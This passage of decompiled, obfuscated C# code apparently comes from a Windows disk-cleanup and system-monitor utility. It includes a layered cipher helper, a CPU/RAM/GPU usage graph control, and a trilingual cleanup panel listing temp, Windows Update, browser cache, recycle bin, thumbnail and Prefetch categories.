	public override _0005 _0005_2008_2006_2000_0008(_0005 _0008)
	{
		base._0008(_0008._0008());
		switch (_0008._0008())
		{
		case 15:
			this._0008(Convert.ToByte(((_0008_2001_2000)_0008)._0008()));
			break;
		case 12:
			this._0008(((_0002_2001_2000)_0008)._0008());
			break;
		case 26:
			this._0008(((_0006_2008)_0008)._0008());
			break;
		case 1:
			this._0008(((_000F)_0008)._0008());
			break;
		case 17:
			this._0008(((_000E_2003)_0008)._0008());
			break;
		case 16:
			this._0008(((_0008_2006)_0008)._0008());
			break;
		case 3:
			this._0008(((_000F_2008)_0008)._0008());
			break;
		case 13:
			this._0008(((_000E_2009)_0008)._0008());
			break;
		case 14:
			this._0008((long)((_0006_200B)_0008)._0008());
			break;
		case 19:
			this._0008(Convert.ToInt64(((_0008_0003)_0008)._0008()));
			break;
		case 7:
			this._0008(Convert.ToInt64(((_0008_200A)_0008)._0008()));
			break;
		case 0:
			this._0008((long)((_0005_2003)_0008)._0008());
			break;
		case 20:
			this._0008((long)(ulong)((_0003_2006)_0008)._0008());
			break;
		case 22:
			this._0008((long)((_000F_2007)_0008)._0008());
			break;
		case 8:
			this._0008((long)((_0005_2009)_0008)._0008());
			break;
		default:
			throw new ArgumentOutOfRangeException();
		}
		return this;
	}
}
internal abstract class _000E_200A
{
	private readonly SymmetricAlgorithm[] m__0008;

	public _000E_200A(byte[] _0008, long _000E)
		: this(_0008, _000E_200A._0008(_000E))
	{
	}

	public _000E_200A(byte[] _0008, byte[] _000E)
	{
		_0006_2004_2000 obj = new _0006_2004_2000(_0008, _000E, 1);
		SymmetricAlgorithm[] array = new SymmetricAlgorithm[5];
		for (int i = 0; i < 5; i++)
		{
			_0002_2008 obj2 = new _0002_2008(new _000E_2008());
			obj2.Key = obj.GetBytes(obj2.KeySize / 8);
			obj2.IV = obj.GetBytes(obj2._0008() / 8);
			array[i] = obj2;
		}
		this.m__0008 = array;
	}

	protected static int _0008(int _0008)
	{
		return (_0008 + 3) / 4 * 4;
	}

	public static int _000E(int _0008)
	{
		return _000E_200A._0008(_0008 + 4);
	}

	protected static byte[] _0008(long _0008)
	{
		byte[] array = new byte[8];
		_000E_200A._0008(_0008, array, 0);
		return array;
	}

	protected static void _0008(long _0008, byte[] _000E, int _0006)
	{
		_000E[_0006] = (byte)_0008;
		_000E[_0006 + 1] = (byte)(_0008 >> 8);
		_000E[_0006 + 2] = (byte)(_0008 >> 16);
		_000E[_0006 + 3] = (byte)(_0008 >> 24);
		_000E[_0006 + 4] = (byte)(_0008 >> 32);
		_000E[_0006 + 5] = (byte)(_0008 >> 40);
		_000E[_0006 + 6] = (byte)(_0008 >> 48);
		_000E[_0006 + 7] = (byte)(_0008 >> 56);
	}

	protected static int _0008(byte[] _0008, int _000E)
	{
		return _0008[_000E] | (_0008[_000E + 1] << 8) | (_0008[_000E + 2] << 16) | (_0008[_000E + 3] << 24);
	}

	protected static void _0008(int _0008, byte[] _000E, int _0006)
	{
		_000E[_0006] = (byte)_0008;
		_000E[_0006 + 1] = (byte)(_0008 >> 8);
		_000E[_0006 + 2] = (byte)(_0008 >> 16);
		_000E[_0006 + 3] = (byte)(_0008 >> 24);
	}

	protected byte[] _0008(byte[] _0008, bool _000E)
	{
		if (_000E)
		{
			SymmetricAlgorithm[] array = this.m__0008;
			foreach (SymmetricAlgorithm symmetricAlgorithm in array)
			{
				if (_000E)
				{
					using ICryptoTransform cryptoTransform = symmetricAlgorithm.CreateEncryptor();
					_0008 = cryptoTransform.TransformFinalBlock(_0008, 0, _0008.Length);
				}
				else
				{
					using ICryptoTransform cryptoTransform2 = symmetricAlgorithm.CreateDecryptor();
					_0008 = cryptoTransform2.TransformFinalBlock(_0008, 0, _0008.Length);
				}
				_000E = !_000E;
			}
		}
		else
		{
			for (int num = 4; num >= 0; num--)
			{
				SymmetricAlgorithm symmetricAlgorithm2 = this.m__0008[num];
				if (_000E)
				{
					using ICryptoTransform cryptoTransform3 = symmetricAlgorithm2.CreateEncryptor();
					_0008 = cryptoTransform3.TransformFinalBlock(_0008, 0, _0008.Length);
				}
				else
				{
					using ICryptoTransform cryptoTransform4 = symmetricAlgorithm2.CreateDecryptor();
					_0008 = cryptoTransform4.TransformFinalBlock(_0008, 0, _0008.Length);
				}
				_000E = !_000E;
			}
		}
		return _0008;
	}
}
internal static class _000E_200B<_0008>
{
	public static readonly _0008[] _0008 = new _0008[0];
}
public sealed class _000F_0003 : Control
{
	public enum _0008
	{

	}

	private readonly float[] m__0008 = new float[60];

	private readonly float[] m__000E = new float[60];

	private readonly float[] m__0006 = new float[60];

	private int m__0003 = -1;

	private _0008 _0002;

	private readonly Color _0005 = Color.FromArgb(17, 18, 19);

	private readonly Color _000F = Color.FromArgb(28, 30, 32);

	private readonly Color _0008_2001 = Color.FromArgb(70, 85, 100);

	private readonly Color _000E_2001 = Color.FromArgb(110, 130, 150);

	private readonly Color _0006_2001 = Color.FromArgb(30, 110, 130, 150);

	private readonly Color _0003_2001 = Color.FromArgb(110, 130, 150);

	private readonly Color _0002_2001 = Color.FromArgb(40, 45, 50);

	private readonly Color _0005_2001 = Color.FromArgb(220, 230, 240);

	private readonly Color _000F_2001 = Color.FromArgb(80, 95, 110);

	private readonly Color _0008_2004 = Color.FromArgb(110, 130, 150);

	private readonly Color _000E_2004 = Color.FromArgb(123, 168, 143);

	private readonly Color _0006_2004 = Color.FromArgb(168, 139, 110);

	private readonly Color _0003_2004 = Color.FromArgb(235, 236, 238);

	private readonly Color _0002_2004 = Color.FromArgb(140, 143, 150);

	private string _0005_2004 = string.Empty;

	private readonly Font _000F_2004 = new Font(_0006_2004_2002._0008(), 10f, FontStyle.Regular, GraphicsUnit.Pixel);

	private readonly Font _0008_2006 = new Font(_0006_2004_2002._0008(), 11.333334f, FontStyle.Bold, GraphicsUnit.Pixel);

	private readonly Font _000E_2006 = new Font(_0006_2004_2002._0008(), 13.333334f, FontStyle.Bold, GraphicsUnit.Pixel);

	private Bitmap _0006_2006;

	private Size _0003_2006;

	private Pen _0002_2006;

	private SolidBrush _0005_2006;

	private readonly PointF[] _000F_2006 = new PointF[60];

	private readonly PointF[] _0008_200A = new PointF[62];

	private float _000E_200A;

	private float _0006_200A;

	private float _0003_200A;

	private float _0002_200A;

	private float _0005_200A;

	private float _000F_200A;

	private readonly System.Windows.Forms.Timer _0008_2008;

	private readonly Stopwatch _000E_2008 = Stopwatch.StartNew();

	private long _0006_2008;

	public _000F_0003()
	{
		SetStyle(ControlStyles.UserPaint | ControlStyles.ResizeRedraw | ControlStyles.AllPaintingInWmPaint | ControlStyles.OptimizedDoubleBuffer, value: true);
		BackColor = _0005;
		_0002_2006 = new Pen(_000F, 1f);
		_0005_2006 = new SolidBrush(_0008_2001);
		_0008_2008 = new System.Windows.Forms.Timer
		{
			Interval = 8
		};
		_0008_2008.Tick += _0008;
		_0008_2008.Start();
		_0006_2008 = _000E_2008.ElapsedMilliseconds;
		base.MouseClick += _0008;
	}

	public string _0008()
	{
		return _0005_2004;
	}

	public void _0008(string _0008)
	{
		_0005_2004 = _0008;
	}

	public void _0008(float _0008, float _000E, float _0006)
	{
		_0002_200A = _000F_0003._0008(_0008);
		_0005_200A = _000F_0003._0008(_000E);
		_000F_200A = _000F_0003._0008(_0006);
		this.m__0003 = (this.m__0003 + 1) % 60;
		this.m__0008[this.m__0003] = _0008;
		this.m__000E[this.m__0003] = _000E;
		this.m__0006[this.m__0003] = _0006;
	}

	private void _0008(object _0008, EventArgs _000E)
	{
		long elapsedMilliseconds = _000E_2008.ElapsedMilliseconds;
		float num = Math.Max(0.0005f, (float)(elapsedMilliseconds - _0006_2008) / 1000f);
		_0006_2008 = elapsedMilliseconds;
		float num2 = 1f - (float)Math.Exp(-6f * num);
		_000E_200A += (_0002_200A - _000E_200A) * num2;
		_0006_200A += (_0005_200A - _0006_200A) * num2;
		_0003_200A += (_000F_200A - _0003_200A) * num2;
		Invalidate();
	}

	private void _0008(object _0008, MouseEventArgs _000E)
	{
		_0008[] array = new _0008[3]
		{
			(_0008)0,
			(_0008)1,
			(_0008)2
		};
		int num = 46;
		for (int i = 0; i < array.Length; i++)
		{
			if (new Rectangle(num + i * 52, 8, 48, 26).Contains(_000E.Location))
			{
				_0002 = array[i];
				Invalidate();
				break;
			}
		}
	}

	protected override void OnPaint(PaintEventArgs _0008)
	{
		Graphics graphics = _0008.Graphics;
		graphics.SmoothingMode = SmoothingMode.AntiAlias;
		graphics.TextRenderingHint = TextRenderingHint.ClearTypeGridFit;
		graphics.PixelOffsetMode = PixelOffsetMode.HighQuality;
		graphics.Clear(_0005);
		this._0008(graphics);
		_000E(graphics);
		_0006(graphics);
	}

	private void _0008(Graphics _0008)
	{
		if (!string.IsNullOrEmpty(this._0008()))
		{
			SolidBrush solidBrush = new SolidBrush(_0003_2004);
			try
			{
				_0008.DrawString(this._0008(), _000E_2006, solidBrush, new RectangleF(6f, 6f, 360f, 28f), new StringFormat
				{
					LineAlignment = StringAlignment.Center
				});
			}
			finally
			{
				((IDisposable)solidBrush).Dispose();
			}
		}
		string[] array = new string[3] { "CPU", "RAM", "GPU" };
		float[] array2 = new float[3] { _0002_200A, _0005_200A, _000F_200A };
		Color[] array3 = new Color[3] { _0008_2004, _000E_2004, _0006_2004 };
		string[] array4 = new string[3];
		float[] array5 = new float[3];
		float num = 0f;
		for (int i = 0; i < 3; i++)
		{
			array4[i] = $"{array[i]} {array2[i]:0}%";
			array5[i] = _0008.MeasureString(array4[i], _0008_2006).Width;
			num += 14f + array5[i];
			if (i < 2)
			{
				num += 14f;
			}
		}
		float num2 = (float)(base.Width - 12) - num;
		StringFormat format = new StringFormat
		{
			LineAlignment = StringAlignment.Center
		};
		for (int j = 0; j < 3; j++)
		{
			SolidBrush solidBrush2 = new SolidBrush(array3[j]);
			try
			{
				_0008.FillRectangle(solidBrush2, num2, 16f, 8f, 8f);
			}
			finally
			{
				((IDisposable)solidBrush2).Dispose();
			}
			num2 += 14f;
			SolidBrush solidBrush3 = new SolidBrush(_0002_2004);
			try
			{
				_0008.DrawString(array4[j], _0008_2006, solidBrush3, new RectangleF(num2, 6f, array5[j] + 6f, 28f), format);
			}
			finally
			{
				((IDisposable)solidBrush3).Dispose();
			}
			num2 += array5[j] + 14f;
		}
	}

	private void _000E(Graphics _0008)
	{
		RectangleF rectangleF = this._0008();
		if (_0006_2006 == null || _0003_2006 != base.Size)
		{
			_0006_2006?.Dispose();
			_0006_2006 = new Bitmap(base.Width, base.Height);
			_0003_2006 = base.Size;
			using Graphics graphics = Graphics.FromImage(_0006_2006);
			graphics.SmoothingMode = SmoothingMode.AntiAlias;
			graphics.TextRenderingHint = TextRenderingHint.ClearTypeGridFit;
			int[] array = new int[6] { 0, 20, 40, 60, 80, 100 };
			for (int i = 0; i < array.Length; i++)
			{
				int num = array[i];
				float num2 = this._0008((float)num, rectangleF);
				graphics.DrawLine(_0002_2006, rectangleF.Left, num2, rectangleF.Right, num2);
				string s = ((num == 100) ? "100%" : (num + "%"));
				SizeF sizeF = graphics.MeasureString(s, _000F_2004);
				graphics.DrawString(s, _000F_2004, _0005_2006, rectangleF.Left - sizeF.Width - 4f, num2 - sizeF.Height / 2f);
			}
			array = new int[5] { 60, 45, 30, 15, 0 };
			for (int i = 0; i < array.Length; i++)
			{
				int num3 = array[i];
				float num4 = this._0008(num3, rectangleF);
				string s2 = ((num3 == 0) ? "0s" : (num3 + "s"));
				SizeF sizeF2 = graphics.MeasureString(s2, _000F_2004);
				graphics.DrawString(s2, _000F_2004, _0005_2006, num4 - sizeF2.Width / 2f, rectangleF.Bottom + 4f);
			}
		}
		_0008.DrawImageUnscaled(_0006_2006, 0, 0);
	}

	private void _0006(Graphics _0008)
	{
		if (this.m__0003 >= 0)
		{
			RectangleF rectangleF = this._0008();
			this._0008(_0008, this.m__0008, _0008_2004, rectangleF);
			this._0008(_0008, this.m__000E, _000E_2004, rectangleF);
			this._0008(_0008, this.m__0006, _0006_2004, rectangleF);
		}
	}

	private void _0008(Graphics _0008, float[] _000E, Color _0006, RectangleF _0003)
	{
		int num = 60;
		for (int i = 0; i < num; i++)
		{
			int num2 = (this.m__0003 + 1 + i) % 60;
			float num3 = _0003.Left + (float)i / 59f * _0003.Width;
			float num4 = this._0008(_000E[num2], _0003);
			_000F_2006[i] = new PointF(num3, num4);
		}
		using (Pen pen = new Pen(_0006, 1.8f)
		{
			LineJoin = LineJoin.Round
		})
		{
			_0008.DrawLines(pen, _000F_2006);
		}
		PointF pointF = _000F_2006[num - 1];
		SolidBrush solidBrush = new SolidBrush(_0006);
		try
		{
			_0008.FillEllipse(solidBrush, pointF.X - 3f, pointF.Y - 3f, 6f, 6f);
		}
		finally
		{
			((IDisposable)solidBrush).Dispose();
		}
	}

	private void _0003(Graphics _0008)
	{
		float num = ((_0002 == (_0008)0) ? _0002_200A : ((_0002 == (_0008)2) ? _0006_200A : _0003_200A));
		string s = $"{num:0}%";
		RectangleF layoutRectangle = new RectangleF(base.Width - 60, 10f, 56f, 22f);
		SolidBrush solidBrush = new SolidBrush(Color.FromArgb(200, 215, 235));
		try
		{
			_0008.DrawString(s, _000E_2006, solidBrush, layoutRectangle, new StringFormat
			{
				Alignment = StringAlignment.Far,
				LineAlignment = StringAlignment.Center
			});
		}
		finally
		{
			((IDisposable)solidBrush).Dispose();
		}
	}

	private RectangleF _0008()
	{
		return new RectangleF(46f, 40f, base.Width - 46 - 12, base.Height - 40 - 26);
	}

	private float _0008(float _0008, RectangleF _000E)
	{
		return _000E.Bottom - _0008 / 100f * _000E.Height;
	}

	private float _0008(int _0008, RectangleF _000E)
	{
		return _000E.Left + (1f - (float)_0008 / 60f) * _000E.Width;
	}

	private float[] _0008()
	{
		if (_0002 != 0)
		{
			if (_0002 != (_0008)2)
			{
				return this.m__0006;
			}
			return this.m__000E;
		}
		return this.m__0008;
	}

	private static float _0008(float _0008)
	{
		return Math.Max(0f, Math.Min(100f, _0008));
	}

	private static float _0008(float _0008, float _000E, float _0006)
	{
		return _0008 + (_000E - _0008) * _0006;
	}

	private static GraphicsPath _0008(Rectangle _0008, int _000E)
	{
		GraphicsPath graphicsPath = new GraphicsPath();
		graphicsPath.AddArc(_0008.X, _0008.Y, _000E * 2, _000E * 2, 180f, 90f);
		graphicsPath.AddArc(_0008.Right - _000E * 2, _0008.Y, _000E * 2, _000E * 2, 270f, 90f);
		graphicsPath.AddArc(_0008.Right - _000E * 2, _0008.Bottom - _000E * 2, _000E * 2, _000E * 2, 0f, 90f);
		graphicsPath.AddArc(_0008.X, _0008.Bottom - _000E * 2, _000E * 2, _000E * 2, 90f, 90f);
		graphicsPath.CloseFigure();
		return graphicsPath;
	}

	protected override void Dispose(bool _0008)
	{
		if (_0008)
		{
			_0008_2008?.Stop();
			_0008_2008?.Dispose();
			_0006_2006?.Dispose();
			_0002_2006?.Dispose();
			_0005_2006?.Dispose();
			_000F_2004?.Dispose();
			_0008_2006?.Dispose();
			_000E_2006?.Dispose();
		}
		base.Dispose(_0008);
	}
}
public enum _000F_0010
{

}
public sealed class _000F_0016 : UserControl
{
	private sealed class _0002 : _0002_2006_2004._0008
	{
		[Serializable]
		private new sealed class _0008
		{
			public static readonly _0008 _0008 = new _0008();

			public static Comparison<_0003_2000_200B._0008> _000E;

			internal int _0008(_0003_2000_200B._0008 _0008, _0003_2000_200B._0008 _000E)
			{
				return _000E._0005.CompareTo(_0008._0005);
			}
		}

		private new readonly _000F_0016 m__0008;

		private new int _000E = -1;

		public _0002(_000F_0016 _0008)
		{
			this.m__0008 = _0008;
		}

		public new static int _0008(int _0008)
		{
			return Math.Max(20 + _0008 * 62 + 14 + 18, 236);
		}

		private new int _0008()
		{
			return Math.Max(200, _0006() - 8 - 260 - 32);
		}

		private new Rectangle _0008(int _0008)
		{
			return new Rectangle(0, 20 + _0008 * 62, 8 + this._0008() + 8, 62);
		}

		private new int _0008(Point _0008)
		{
			for (int i = 0; i < this.m__0008.m__000E.Count; i++)
			{
				if (this._0008(i).Contains(_0008))
				{
					return i;
				}
			}
			return -1;
		}

		private new bool _0008(int _0008)
		{
			if (_0008 >= 0 && this.m__0008.m__0006 == (_000F)2)
			{
				return this.m__0008.m__000E[_0008]._0005 > 0;
			}
			return false;
		}

		protected override void _0006_200A_2007_2008_2006_2000_0008(MouseEventArgs _0008)
		{
			int num = this._0008(_0008.Location);
			if (num != _000E)
			{
				_000E = num;
				Cursor = (this._0008(num) ? Cursors.Hand : Cursors.Default);
				Invalidate();
			}
			base._0006_200A_2007_2008_2006_2000_0008(_0008);
		}

		protected override void OnMouseLeave(EventArgs _0008)
		{
			if (_000E >= 0)
			{
				_000E = -1;
				Cursor = Cursors.Default;
				Invalidate();
			}
			base.OnMouseLeave(_0008);
		}

		protected override void _0006_200A_2007_2008_2006_2000_0003(MouseEventArgs _0008)
		{
			if (_0008.Button == MouseButtons.Left)
			{
				this.m__0008._0008(this._0008(_0008.Location));
			}
			base._0006_200A_2007_2008_2006_2000_0003(_0008);
		}

		private static string _0008(string _0008)
		{
			return _0008 switch
			{
				"temp" => _0006_2007_2002._0008("User and Windows Temp folders", "Pasta Temp do usuário e do Windows", "Carpeta Temp del usuario y de Windows"), 
				"wupdate" => _0006_2007_2002._0008("Files downloaded by Windows Update", "Arquivos baixados pelo Windows Update", "Archivos descargados por Windows Update"), 
				"browser" => _0006_2007_2002._0008("Chrome and Edge, default profile", "Chrome e Edge, perfil padrão", "Chrome y Edge, perfil predeterminado"), 
				"recycle" => _0006_2007_2002._0008("Items you already deleted", "Itens que você já apagou", "Elementos que ya borraste"), 
				"thumbs" => _0006_2007_2002._0008("Explorer thumbnails and icons", "Miniaturas e ícones do Explorer", "Miniaturas e íconos del Explorador"), 
				"prefetch" => _0006_2007_2002._0008("App startup .pf files", "Arquivos .pf de inicialização de apps", "Archivos .pf de inicio de apps"), 
				_ => string.Empty, 
			};
		}

		protected override void _0008_2008_2006_2000_0008(Graphics _0008)
		{
			List<_0003_2000_200B._0008> list = this.m__0008.m__000E;
			_000F obj = this.m__0008.m__0006;
			int num = this._0008();
			float num2 = 8f;
			Font font = _0006_2006_200B._0008(10.5f, (_000F_0010)500);
			Font font2 = _0006_2006_200B._000E(11f, (_000F_0010)400);
			Font font3 = _0006_2006_200B._0008(13.5f, (_000F_0010)400);
			Font font4 = _0006_2006_200B._0008(12f, (_000F_0010)400);
			Font font5 = _0006_2006_200B._000E(12.5f, (_000F_0010)400);
			int num3 = 0;
			foreach (_0003_2000_200B._0008 item in list)
			{
				if (item._0003 && item._0005 > 0)
				{
					num3++;
				}
			}
			SolidBrush solidBrush = new SolidBrush(_0003_2001);
			try
			{
				_0005_2007_200B._0008(_0008, _0006_2007_2002._0008("WHAT TO CLEAN", "O QUE LIMPAR", "QUÉ LIMPIAR"), font, solidBrush, num2, 1f, 0.8f);
				string text = num3 + "/" + list.Count;
				_0005_2007_200B._0008(_0008, text, font2, solidBrush, num2 + (float)num - _0005_2007_200B._0008(_0008, text, font2), 0f);
			}
			finally
			{
				((IDisposable)solidBrush).Dispose();
			}
			for (int i = 0; i < list.Count; i++)
			{
				_0003_2000_200B._0008 obj2 = list[i];
				Rectangle rect = this._0008(i);
				bool flag = obj2._0003 && obj2._0005 > 0;
				if (i == _000E && this._0008(i))
				{
					SolidBrush solidBrush2 = new SolidBrush(Color.FromArgb(18, 18, 18));
					try
					{
						_0008.FillRectangle(solidBrush2, rect);
					}
					finally
					{
						((IDisposable)solidBrush2).Dispose();
					}
				}
				Pen pen = new Pen(Color.FromArgb(28, 28, 28), 1f);
				try
				{
					_0008.DrawLine(pen, 0, rect.Bottom - 1, rect.Right, rect.Bottom - 1);
				}
				finally
				{
					((IDisposable)pen).Dispose();
				}
				RectangleF rectangleF = new RectangleF(num2 + 0.75f, (float)rect.Y + 23f + 0.75f, 14.5f, 14.5f);
				using (GraphicsPath path = _0005_2007_200B._0008(rectangleF, 3.5f))
				{
					if (flag)
					{
						SolidBrush solidBrush3 = new SolidBrush(_000E_2001);
						try
						{
							_0008.FillPath(solidBrush3, path);
						}
						finally
						{
							((IDisposable)solidBrush3).Dispose();
						}
						using Pen pen2 = new Pen(Color.FromArgb(11, 11, 11), 1.8f)
						{
							StartCap = LineCap.Round,
							EndCap = LineCap.Round,
							LineJoin = LineJoin.Round
						};
						_0008.DrawLines(pen2, new PointF[3]
						{
							new PointF(rectangleF.X + 3.6f, rectangleF.Y + 7.6f),
							new PointF(rectangleF.X + 6.2f, rectangleF.Y + 10.1f),
							new PointF(rectangleF.X + 11f, rectangleF.Y + 4.6f)
						});
					}
					else
					{
						Pen pen3 = new Pen(Color.FromArgb(58, 58, 58), 1.5f);
						try
						{
							_0008.DrawPath(pen3, path);
						}
						finally
						{
							((IDisposable)pen3).Dispose();
						}
					}
				}
				string text2 = ((obj == (_000F)1 || obj == (_000F)0) ? "—" : _0003_2000_200B._0008(obj2._0005));
				float num4 = _0005_2007_200B._0008(_0008, text2, font5);
				float num5 = _0005_2007_200B._0008(_0008, font5);
				using (SolidBrush solidBrush4 = new SolidBrush(flag ? _000E_2001 : _0002_2001))
				{
					_0005_2007_200B._0008(_0008, text2, font5, solidBrush4, num2 + (float)num - num4, (float)rect.Y + (62f - num5) / 2f);
				}
				float num6 = num2 + 30f;
				float num7 = Math.Max(1f, num2 + (float)num - num4 - 16f - num6);
				float num8 = _0005_2007_200B._0008(_0008, font3);
				float num9 = _0005_2007_200B._0008(_0008, font4);
				float num10 = (float)rect.Y + (62f - (num8 + 2f + num9)) / 2f;
				using (SolidBrush solidBrush5 = new SolidBrush(flag ? _000E_2001 : _0006_2001))
				{
					_0005_2007_200B._0008(_0008, _0005_2007_200B._0008(_0008, obj2._000E, font3, num7, 0f), font3, solidBrush5, num6, num10);
				}
				SolidBrush solidBrush6 = new SolidBrush(_0006_2001);
				try
				{
					_0005_2007_200B._0008(_0008, _0005_2007_200B._0008(_0008, _000F_0016._0002._0008(obj2._0008), font4, num7, 0f), font4, solidBrush6, num6, num10 + num8 + 2f);
				}
				finally
				{
					((IDisposable)solidBrush6).Dispose();
				}
			}
			SolidBrush solidBrush7 = new SolidBrush(_0002_2001);
			try
			{
				_0005_2007_200B._0008(_0008, _0005_2007_200B._0008(_0008, _0006_2007_2002._0008("Files in use are skipped. The total only counts what actually left.", "Arquivos em uso são pulados. O total conta só o que realmente saiu.", "Los archivos en uso se omiten. El total cuenta solo lo que realmente salió."), font4, num, 0f), font4, solidBrush7, num2, 20 + list.Count * 62 + 14);
			}
			finally
			{
				((IDisposable)solidBrush7).Dispose();
			}
			this._0008(_0008, num2 + (float)num + 32f);
		}

		private void _0008(Graphics _0008, float _000E)
		{
			List<_0003_2000_200B._0008> collection = this.m__0008.m__000E;
			_000F obj = this.m__0008.m__0006;
			bool flag = obj == (_000F)4;
			bool flag2 = obj == (_000F)1 || obj == (_000F)0;
			Font font = _0006_2006_200B._0008(10.5f, (_000F_0010)500);
			Font font2 = _0006_2006_200B._0008(32f, (_000F_0010)600);
			Font font3 = _0006_2006_200B._0008(13f, (_000F_0010)400);
			Font font4 = _0006_2006_200B._0008(12f, (_000F_0010)400);
			Font font5 = _0006_2006_200B._000E(11.5f, (_000F_0010)400);
			float num = 260f;
			float num2 = 42f + _0005_2007_200B._0008(_0008, font2) + 2f + _0005_2007_200B._0008(_0008, font3) + 14f + 6f + 14f + 3f * (_0005_2007_200B._0008(_0008, font4) + 6f) - 6f + 18f;
			using (GraphicsPath path = _0005_2007_200B._0008(new RectangleF(_000E + 0.5f, 0.5f, num - 1f, num2 - 1f), 8f))
			{
				SolidBrush solidBrush = new SolidBrush(Color.FromArgb(18, 18, 18));
				try
				{
					_0008.FillPath(solidBrush, path);
				}
				finally
				{
					((IDisposable)solidBrush).Dispose();
				}
				Pen pen = new Pen(Color.FromArgb(34, 34, 34), 1f);
				try
				{
					_0008.DrawPath(pen, path);
				}
				finally
				{
					((IDisposable)pen).Dispose();
				}
			}
			float num3 = 18f;
			SolidBrush solidBrush2 = new SolidBrush(_0003_2001);
			try
			{
				_0005_2007_200B._0008(_0008, flag ? _0006_2007_2002._0008("FREED", "LIBERADO", "LIBERADO") : _0006_2007_2002._0008("RECOVERABLE", "RECUPERÁVEL", "RECUPERABLE"), font, solidBrush2, _000E + 20f, num3, 0.8f);
			}
			finally
			{
				((IDisposable)solidBrush2).Dispose();
			}
			num3 += 24f;
			long num4 = this.m__0008._000E();
			string text = (flag2 ? _0006_2007_2002._0008("Analyzing…", "Analisando…", "Analizando…") : _0003_2000_200B._0008(flag ? this.m__0008.m__0003 : this.m__0008._0008()));
			string text2 = (flag2 ? _0006_2007_2002._0008("reading the disk", "lendo o disco", "leyendo el disco") : (flag ? _0006_2007_2002._0008("Cleanup finished", "Limpeza concluída", "Limpieza terminada") : ((obj == (_000F)3) ? _0006_2007_2002._0008("cleaning…", "limpando…", "limpiando…") : (_0006_2007_2002._0008("of", "de", "de") + " " + _0003_2000_200B._0008(num4) + " " + _0006_2007_2002._0008("found", "encontrados", "encontrados")))));
			SolidBrush solidBrush3 = new SolidBrush(_000E_2001);
			try
			{
				Font font6 = (flag2 ? _0006_2006_200B._0008(22f, (_000F_0010)600) : font2);
				_0005_2007_200B._0008(_0008, text, font6, solidBrush3, _000E + 20f, num3, -0.6f);
				num3 += _0005_2007_200B._0008(_0008, font2) + 2f;
			}
			finally
			{
				((IDisposable)solidBrush3).Dispose();
			}
			SolidBrush solidBrush4 = new SolidBrush(_0006_2001);
			try
			{
				_0005_2007_200B._0008(_0008, _0005_2007_200B._0008(_0008, text2, font3, num - 40f, 0f), font3, solidBrush4, _000E + 20f, num3);
			}
			finally
			{
				((IDisposable)solidBrush4).Dispose();
			}
			num3 += _0005_2007_200B._0008(_0008, font3) + 14f;
			List<_0003_2000_200B._0008> list = new List<_0003_2000_200B._0008>(collection);
			list.Sort(_000F_0016._0002._0008._0008._0008);
			string[] array = new string[3];
			long[] array2 = new long[3];
			for (int i = 0; i < list.Count; i++)
			{
				int num5 = Math.Min(i, 2);
				array2[num5] += list[i]._0005;
				if (i < 2)
				{
					array[i] = list[i]._000E;
				}
			}
			array[2] = _0006_2007_2002._0008("Others", "Outros", "Otros");
			Color[] array3 = new Color[3]
			{
				_000E_2001,
				Color.FromArgb(154, 154, 154),
				Color.FromArgb(85, 85, 85)
			};
			float num6 = num - 40f;
			float num7 = _000E + 20f;
			SolidBrush solidBrush5 = new SolidBrush(Color.FromArgb(38, 38, 38));
			try
			{
				_0008.FillRectangle(solidBrush5, num7, num3, num6, 6f);
			}
			finally
			{
				((IDisposable)solidBrush5).Dispose();
			}
			if (num4 > 0 && !flag2)
			{
				float num8 = num7;
				for (int j = 0; j < 3; j++)
				{
					float num9 = num6 * (float)array2[j] / (float)num4;
					if (!(num9 <= 0.5f))
					{
						SolidBrush solidBrush6 = new SolidBrush(array3[j]);
						try
						{
							_0008.FillRectangle(solidBrush6, num8, num3, Math.Max(1f, num9 - ((j < 2) ? 2f : 0f)), 6f);
						}
						finally
						{
							((IDisposable)solidBrush6).Dispose();
						}
						num8 += num9;
					}
				}
			}
			num3 += 20f;
			for (int k = 0; k < 3; k++)
			{
				float num10 = _0005_2007_200B._0008(_0008, font4);
				SolidBrush solidBrush7 = new SolidBrush(array3[k]);
				try
				{
					_0008.FillRectangle(solidBrush7, _000E + 20f, num3 + (num10 - 8f) / 2f, 8f, 8f);
				}
				finally
				{
					((IDisposable)solidBrush7).Dispose();
				}
				string text3 = (flag2 ? "—" : _0003_2000_200B._0008(array2[k]));
				float num11 = _0005_2007_200B._0008(_0008, text3, font5);
				SolidBrush solidBrush8 = new SolidBrush(_000E_2001);
				try
				{
					_0005_2007_200B._0008(_0008, text3, font5, solidBrush8, _000E + num - 20f - num11, num3 + 1f);
				}
				finally
				{
					((IDisposable)solidBrush8).Dispose();
				}
				SolidBrush solidBrush9 = new SolidBrush(_0006_2001);
				try
				{
					_0005_2007_200B._0008(_0008, _0005_2007_200B._0008(_0008, array[k] ?? string.Empty, font4, num - 40f - 16f - num11 - 8f, 0f), font4, solidBrush9, _000E + 20f + 16f, num3);
				}
				finally
				{
					((IDisposable)solidBrush9).Dispose();
				}
				num3 += num10 + 6f;
			}
		}
	}

	[StructLayout(LayoutKind.Auto)]
	private struct _0003 : IAsyncStateMachine
	{
		public int _0008;

		public AsyncVoidMethodBuilder _000E;

		public _000F_0016 _0006;

		private TaskAwaiter _0003;

		private void MoveNext()
		{
			int num = _0008;
			_000F_0016 obj = _0006;
			try
			{
				if (num == 0)
				{
					goto IL_0086;
				}
				_0008 obj2 = new _0008();
				if (obj.m__0006 != (_000F)1 && obj.m__0006 != (_000F)3)
				{
					obj.m__0006 = (_000F)1;
					List<_0003_2000_200B._0008>.Enumerator enumerator = obj.m__000E.GetEnumerator();
					try
					{
						while (enumerator.MoveNext())
						{
							_0003_2000_200B._0008 current = enumerator.Current;
							current._0003 = current._0006;
						}
					}
					finally
					{
						if (num < 0)
						{
							((IDisposable)enumerator).Dispose();
						}
					}
					obj._0002();
					obj2._0008 = obj.m__000E;
					goto IL_0086;
				}
				goto end_IL_000e;
				IL_0086:
				try
				{
					TaskAwaiter awaiter;
					if (num != 0)
					{
						awaiter = Task.Run((Action)obj2._0008).GetAwaiter();
						if (!awaiter.IsCompleted)
						{
							num = (_0008 = 0);
							_0003 = awaiter;
							_000E.AwaitUnsafeOnCompleted(ref awaiter, ref this);
							return;
						}
					}
					else
					{
						awaiter = _0003;
						_0003 = default(TaskAwaiter);
						num = (_0008 = -1);
					}
					awaiter.GetResult();
				}
				catch (Exception)
				{
				}
				if (!obj.IsDisposed)
				{
					obj.m__0006 = (_000F)2;
					obj._0002();
				}
				end_IL_000e:;
			}
